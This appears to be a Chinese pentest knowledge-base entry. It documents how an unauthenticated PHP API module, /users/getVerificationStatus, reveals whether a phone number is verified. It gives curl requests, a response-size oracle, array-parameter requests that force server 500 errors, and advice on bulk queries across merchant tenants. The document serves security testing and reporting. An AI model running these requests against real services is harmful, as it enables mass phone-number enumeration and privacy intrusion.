# PHP module 路由网关：/users/getVerificationStatus 匿名手机号核验状态查询

## 0. 适用面与前置条件

- 目标后端为自研 PHP 网关：所有业务动作收敛到 `POST /api/v1/index.php`，靠 `application/x-www-form-urlencoded` 的 `module=` 参数分发（形如 `/users/xxx`、`/merchants/xxx`）。
- 统一响应包裹：`{"status":"SUCCESS|ERROR","data":...,"timestamp":"...","runTime":N}` —— 该类网关的可靠指纹。
- 零账号、零 Cookie、零 token、零 captcha 即可测试；只需 HTTPS 可达目标。
- **必须 `curl --noproxy '*'` 直连**：平台代理对该类目标 TLS 中断会改写响应，造成假阴性。
- 需要一个有效 merchantId：从 SPA bundle、首页内联 CONFIG 或 `module=/merchants/getPublicInfo` 取（本实例 50307）。
- **方法论基线见 kb#1334**（「Invalid Action! / Invalid Access! / SUCCESS」三态 oracle）。本条是同网关的第二个实证模块，增量在于：参数契约逐档分层、数组化 500 证明参数真实消费、Host 维度假阳性纠正。

## 1. 先打两条基线（必做）

```bash
T=https://<TARGET>; MID=<MERCHANT_ID>
# ① 未注册路由阴性基线
curl -s --noproxy '*' -X POST "$T/api/v1/index.php" \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data "module=/zzqxNope/zzqxNope&merchantId=$MID"
# 期望 200 / ~108B {"status":"ERROR","data":{"message":"Invalid Action!"}}

# ② 已注册受保护基线
curl -s --noproxy '*' -X POST "$T/api/v1/index.php" \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data "module=/users/getCredit&merchantId=$MID"
# 期望 200 / ~108B {"status":"ERROR","data":{"message":"Invalid Access!"}}
```

三态互斥：`Invalid Action!` = 未注册；`Invalid Access!` = 已注册但鉴权拦截；`SUCCESS` + 业务 data = 已注册且未做鉴权校验。

## 2. 目标模块（POST 调 GET 语义）

```bash
curl -s --noproxy '*' -X POST "https://<TARGET>/api/v1/index.php" \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data 'module=/users/getVerificationStatus&merchantId=<MID>&mobile=61400000000'
# → 200 / 93B
# {"status":"SUCCESS","data":{"status":0},"timestamp":"2026-11-10T23:05:41+00:00","runTime":39}
```

单数镜像 `module=/user/getVerificationStatus&mobile=61400000000` 同样匿名 SUCCESS（200/93B）——两个 module 名都要试。

业务语义（前端 app.js 原文）：`i=_.getVar("trackingCode"); i? $.post("/users/getVerificationStatus",{mobile:t,trackingCode:i},function(t){1===parseInt(t.status)?(...渲染 "Your mobile number is successfully verified")})`。即 `status===1` 表示该手机号已验证；trackingCode 存于 localStorage/url var，由一个 64 字符 postMessage 写入。

## 3. 参数契约逐档标定（判据表）

同批 2.2s 串行，共 10 发：

| 输入 | 回执 |
|---|---|
| 完全不传参 | 200 / 108B `{"message":"Invalid Mobile."}` |
| 只传 merchantId | 200 / 108B `{"message":"Invalid Mobile."}` |
| `mobile=+61400000000` | 200 / 111B `{"message":"Invalid Mobile No."}` ← 国家前缀/格式校验 |
| `mobile=61000000000` | 200 / 111B `{"message":"Invalid Mobile No."}` |
| `mobile=abc` | 200 / 108B `{"message":"Invalid Mobile."}` |
| `mobile=61400000000&merchantId=99999` | 200 / 110B `{"message":"Invalid Merchant."}` ← 租户校验先于业务 |
| `mobile=61400000000&merchantId=<其他有效租户>` | 200 / 93B `SUCCESS status=0` |
| 只传 trackingCode（不传 mobile） | 200 / 108B `{"message":"Invalid Mobile."}` |
| mobile + trackingCode 双给 | 200 / 93B `SUCCESS status=0` |
| 附带无关参数 background=1&liveTxRanking=1 | 200 / 93B（无关参数被忽略） |

用途：三档体积（108/110/111B）本身就是 oracle，可反推手机号格式规则与 tenant 是否存在。

## 4. 证明 handler 真实消费参数：数组化 500 oracle

```bash
# mobile 按 string 读取，数组化触发类型错位
curl -s -o /dev/null -w '%{http_code} %{size_download}\n' --noproxy '*' -X POST \
  "https://<TARGET>/api/v1/index.php" \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data 'module=/users/getVerificationStatus&mobile=61400000000&mobile[]=x'
# → 500 / 41B Internal Server Error

# trackingCode 同理
--data 'module=/users/getVerificationStatus&merchantId=<MID>&mobile=61400000000&trackingCode[]=x'
# → 500 / 41B
```

意义：证明 mobile / trackingCode 两个参数名被 bootstrap 真实读取并消费，**排除 SPA 回退、通配兜底与假 SUCCESS**。

## 5. 同批已注册受保护动作（不要误报为绕过）

```bash
--data 'module=/member/register&merchantId=<MID>&mobile=61400000000&name=Qa71548&password=<REDACTED>'
# → 200 / 108B {"status":"ERROR","data":{"message":"Invalid Access!"}}
--data 'module=/users/tracking&trackingCode=<64hex>&userAgent=Mozilla/5.0&ip=127.0.0.1'
# → 200 / 108B {"status":"ERROR","data":{"message":"Invalid Access!"}}
```

两者补 verificationCode、换参数形态均恒 108B 不分叉 ⇒ 鉴权门在参数解析之前，属「已注册但需会话」，**不构成绕过**。

## 6. Host 维度假阳性（本条最重要的教训）

此前把 `/users/getVerificationStatus` 记为「已注册受保护」，是 `Host: 127.0.0.1` 的 default-deny block 造成的假阳性：该 block 把主站上四态互斥的 module **统一抹成 `Invalid Access!`**，连公开基线 `/merchants/getPublicInfo`（主站 Host 下 588411B SUCCESS）与免鉴权 `getPage` 都变成 `Invalid Access!`。

⇒ 判定 module 鉴权状态时，必须用**真实站点 Host**（或至少与基线同 Host）复测；Host 变化会整体改变回执分布，跨 Host 混用结论必然误判。这是「端点存在性 oracle」类测试的通用陷阱。

## 7. 影响与边界

- **影响（low）**：零凭据可对任意合法格式手机号查询其在该租户下的核验状态（0/1），可作「该号是否已注册且已验证」的前筛；配合 merchantId 枚举可跨 500+ 租户批量调用；同时以 111B/108B/110B 三档泄露手机号格式规则与租户存在性。
- **边界**：未取得任何真实用户的姓名、余额或会话；`status=1` 的阳性样本本轮未能构造（无已验证账号），故不提级至 medium。
- **未闭环**：① trackingCode 为真值时是否让 status 从 0 翻 1、能否跨用户复用——需真实 trackingCode 样本；② 同 handler 是否接受 walletId/userId 等其它键（仅用数组化 500 证明 mobile/trackingCode 被消费，未穷举）；③ 匿名白名单仍是手写枚举，应继续按 action 名扫描（呼应 kb#1334 §6）。

## 8. 常见失败原因

| 现象 | 原因 / 处理 |
|---|---|
| 返回 HTML / SPA 外壳 | 打到了前端 hash 路由；必须打 `/api/v1/index.php` |
| 所有 module 都 `Invalid Action!` | module 名拼错 / 大小写 / 缺前导斜杠；从 SPA bundle 的 API 清单取准确路径；单数/复数两种控制器名都试 |
| 所有 module 都 `Invalid Access!` | 可能用了非站点 Host（如 127.0.0.1）触发 default-deny；换真实域名 Host 复测 |
| `Invalid Merchant.` | merchantId 不匹配该 Host/租户；换 SPA 里的有效 ID |
| `Invalid Mobile No.` | 手机号未带合法国家前缀或位数不对；按 111B 分支反推格式 |
| 响应被改写 / 体积异常 | 走了本地代理；`--noproxy '*'` 直连，必要时 `--resolve <domain>:443:<IP>` |
| `status=0` 以为失败 | 0 是「未核验」，接口本身已返回 SUCCESS；可达性由 SUCCESS 证明，不代表没命中 |